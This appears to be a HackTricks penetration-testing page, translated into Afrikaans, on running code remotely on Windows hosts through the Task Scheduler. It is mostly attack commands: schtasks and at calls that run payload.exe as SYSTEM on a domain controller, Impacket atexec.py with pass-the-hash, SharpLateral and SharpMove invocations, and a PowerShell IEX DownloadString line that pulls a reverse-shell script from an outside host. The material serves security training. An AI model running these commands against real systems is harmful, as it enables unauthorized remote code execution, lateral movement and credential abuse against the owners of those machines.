# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Hoe dit werk

Met administratiewe toegang tot ’n Windows-gasheer kan ’n operateur ’n geskeduleerde taak op afstand skep en begin. Die `/S`-opsie kies die afgeleë gasheer, `/U` en `/P` verskaf geloofsbriewe om die taak te skep wanneer nodig, en `/RU` kies die rekening waaronder die taak loop. Die opdrag waarna `/TR` verwys, moet op die afgeleë stelsel bestaan.<sup>[[1]](#references)</sup>

Die ouer `at`-opdrag kan ook ’n opdrag op ’n afgeleë gasheer skeduleer wanneer die Schedule-diens loop. Dit voer geskeduleerde take onder die diensrekening uit, wat gewoonlik `SYSTEM` is:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Skep die taak en begin dit dan:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Byvoorbeeld:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Gebruik ’n geldige weeklikse skedule vir ’n herhalende weeklikse taak en spesifiseer die dag uitdruklik:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

’n Taakaksie kan PowerShell ook direk aanroep. Die volgende laboratoriumvoorbeeld laai ’n skrip af en voer dit uit; huisves die loonvrag slegs op infrastruktuur wat vir die assessering gemagtig is:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket se `atexec.py` outomatiseer uitvoering van opdragte op afstand deur die Task Scheduler-diens en aanvaar wagwoord-, NTLM-hash- of Kerberos-verifikasie.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` deur SMB

Voer opdragte uit via die Taakskeduleerder (met _\pipe\atsvc_ via SMB).\
In **kali** is dit geleë in /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral en SharpMove

SharpLateral bied ’n metode vir uitvoering met geskeduleerde take:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove bied ’n ander implementering van Task Scheduler:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Meer inligting oor die [**gebruik van schtasks met silwerkaartjies hier**](../active-directory-methodology/silver-ticket.md#host).

Verwyder toetstake ná gebruik:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft Learn - sktasks skep](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - `at`-opdrag](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
